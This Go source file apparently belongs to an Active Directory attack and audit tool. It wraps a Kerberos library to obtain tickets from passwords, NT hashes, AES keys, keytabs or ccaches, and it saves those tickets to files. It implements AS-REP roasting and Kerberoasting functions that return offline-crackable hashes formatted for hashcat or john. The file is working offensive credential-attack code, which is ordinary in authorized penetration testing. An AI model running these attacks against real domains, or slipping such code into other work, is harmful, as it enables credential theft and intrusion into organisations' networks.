package kerberos

import (
	"fmt"
	"path/filepath"
	"strings"
	"time"

	"github.com/Ganron007/AD-IOE/internal/core/fsutil"

	mkerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
	"github.com/TheManticoreProject/Manticore/network/kerberos/v5/attacks"
)

// ClientOptions configures a Kerberos client built from CLI auth material.
type ClientOptions struct {
	Username   string
	Realm      string
	KDC        string
	Password   string
	NTHashHex  string
	AESKeyHex  string
	KeytabPath string
	CCachePath string
	PreferRC4  bool
	// FAST enables Kerberos armoring. FASTArmorCCache optionally selects a
	// separate TGT as armor; otherwise the client's own credential material is
	// used to obtain the armor TGT first.
	FAST            bool
	FASTArmorCCache string
	// Postdate requests a postdated TGT starting at this time.
	Postdate time.Time
	// NoPAC requests service tickets without a PAC (GetTGS includePAC=false).
	NoPAC bool
}

func buildClient(opts ClientOptions) (*mkerberos.KerberosClient, error) {
	username := strings.TrimSpace(opts.Username)
	realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
	kdc := strings.TrimSpace(opts.KDC)
	if username == "" || realm == "" || kdc == "" {
		return nil, fmt.Errorf("kerberos: username, realm and KDC are required")
	}
	kc := mkerberos.NewClient(username, realm, kdc)
	configured := false
	switch {
	case strings.TrimSpace(opts.KeytabPath) != "":
		if err := kc.WithKeytabFile(opts.KeytabPath); err != nil {
			return nil, fmt.Errorf("kerberos: keytab: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.Password) != "":
		kc.WithPassword(opts.Password)
		configured = true
	case strings.TrimSpace(opts.NTHashHex) != "":
		if err := kc.WithNTHash(opts.NTHashHex); err != nil {
			return nil, fmt.Errorf("kerberos: NT hash: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.AESKeyHex) != "":
		if err := kc.WithAESKey(opts.AESKeyHex); err != nil {
			return nil, fmt.Errorf("kerberos: AES key: %w", err)
		}
		configured = true
	case strings.TrimSpace(opts.CCachePath) != "":
		if err := kc.LoadTGTFromCCacheFile(opts.CCachePath); err != nil {
			return nil, fmt.Errorf("kerberos: ccache: %w", err)
		}
		configured = true
	}
	if !configured {
		return nil, fmt.Errorf("kerberos: no credential material supplied (password, hash, AES key, keytab or ccache)")
	}
	if opts.PreferRC4 {
		kc.PreferRC4ServiceTicket()
	}
	if !opts.Postdate.IsZero() {
		kc.WithPostdate(opts.Postdate)
	}
	if opts.FAST {
		armorOpts := ClientOptions{
			Username: username, Realm: realm, KDC: kdc,
			Password: opts.Password, NTHashHex: opts.NTHashHex, AESKeyHex: opts.AESKeyHex,
			KeytabPath: opts.KeytabPath, CCachePath: opts.CCachePath,
		}
		if strings.TrimSpace(opts.FASTArmorCCache) != "" {
			armorOpts = ClientOptions{Username: username, Realm: realm, KDC: kdc, CCachePath: opts.FASTArmorCCache}
		}
		armor, err := buildClient(armorOpts)
		if err != nil {
			return nil, fmt.Errorf("kerberos: FAST armor client: %w", err)
		}
		if err := ensureTGT(armor); err != nil {
			return nil, fmt.Errorf("kerberos: FAST armor TGT: %w", err)
		}
		kc.WithFASTArmorFromClient(armor)
	}
	return kc, nil
}

func ensureTGT(kc *mkerberos.KerberosClient) error {
	if kc.HasTGT() {
		return nil
	}
	if err := kc.GetTGT(); err != nil {
		return fmt.Errorf("kerberos: get TGT: %w", err)
	}
	return nil
}

// GetTGT requests a TGT and optionally saves it as a ccache file.
func GetTGT(opts ClientOptions, outCCache string) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := kc.GetTGT(); err != nil {
		return "", fmt.Errorf("kerberos: get TGT: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		cc, err := kc.ExportTGTCCache()
		if err != nil {
			return "", fmt.Errorf("kerberos: export TGT ccache: %w", err)
		}
		if err := fsutil.MkdirPrivate(filepath.Dir(outCCache)); err != nil {
			return "", fmt.Errorf("kerberos: prepare TGT ccache directory: %w", err)
		}
		if err := cc.Save(outCCache); err != nil {
			return "", fmt.Errorf("kerberos: save TGT ccache: %w", err)
		}
		if err := fsutil.SecureExistingFile(outCCache); err != nil {
			return "", fmt.Errorf("kerberos: secure TGT ccache: %w", err)
		}
	}
	return fmt.Sprintf("TGT obtained for %s@%s", opts.Username, strings.ToUpper(opts.Realm)), nil
}

// GetST requests a service ticket for spn and optionally saves it as a ccache.
func GetST(opts ClientOptions, spn, outCCache string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	if _, _, _, _, err := kc.GetTGS(spn, !opts.NoPAC); err != nil {
		return "", fmt.Errorf("kerberos: get TGS: %w", err)
	}
	if strings.TrimSpace(outCCache) != "" {
		if err := fsutil.MkdirPrivate(filepath.Dir(outCCache)); err != nil {
			return "", fmt.Errorf("kerberos: prepare service ticket ccache directory: %w", err)
		}
		if err := kc.ExportServiceTicketCCacheToFile(spn, outCCache); err != nil {
			return "", fmt.Errorf("kerberos: save service ticket ccache: %w", err)
		}
		if err := fsutil.SecureExistingFile(outCCache); err != nil {
			return "", fmt.Errorf("kerberos: secure service ticket ccache: %w", err)
		}
	}
	return fmt.Sprintf("service ticket obtained for %s", spn), nil
}

// ASREPRoast performs an unauthenticated AS-REQ for username and returns a
// crackable hash in hashcat or john format.
func ASREPRoast(username, realm, kdc, format string) (string, error) {
	if strings.TrimSpace(username) == "" || strings.TrimSpace(realm) == "" || strings.TrimSpace(kdc) == "" {
		return "", fmt.Errorf("kerberos: username, realm and KDC are required")
	}
	res, err := mkerberos.ASREPRoast(username, strings.ToUpper(strings.TrimSpace(realm)), strings.TrimSpace(kdc))
	if err != nil {
		return "", fmt.Errorf("kerberos: AS-REP roast: %w", err)
	}
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatASREPHashWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	case "john":
		return attacks.FormatASREPHashJohnWithSalt(res.Username, res.Realm, res.Salt, res.EncryptionType, res.CipherText)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}

// Kerberoast obtains a TGT and requests a service ticket for spn, returning a
// crackable hash in hashcat or john format.
func Kerberoast(opts ClientOptions, spn, format string) (string, error) {
	if strings.TrimSpace(spn) == "" {
		return "", fmt.Errorf("kerberos: SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	res, err := kc.Kerberoast(spn)
	if err != nil {
		return "", fmt.Errorf("kerberos: Kerberoast: %w", err)
	}
	realm := strings.ToUpper(strings.TrimSpace(opts.Realm))
	switch strings.ToLower(strings.TrimSpace(format)) {
	case "", "hashcat":
		return attacks.FormatTGSHash(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	case "john":
		return attacks.FormatTGSHashJohn(opts.Username, realm, res.SPN, res.EType, res.Cipher)
	default:
		return "", fmt.Errorf("kerberos: invalid hash format %q (valid: hashcat, john)", format)
	}
}
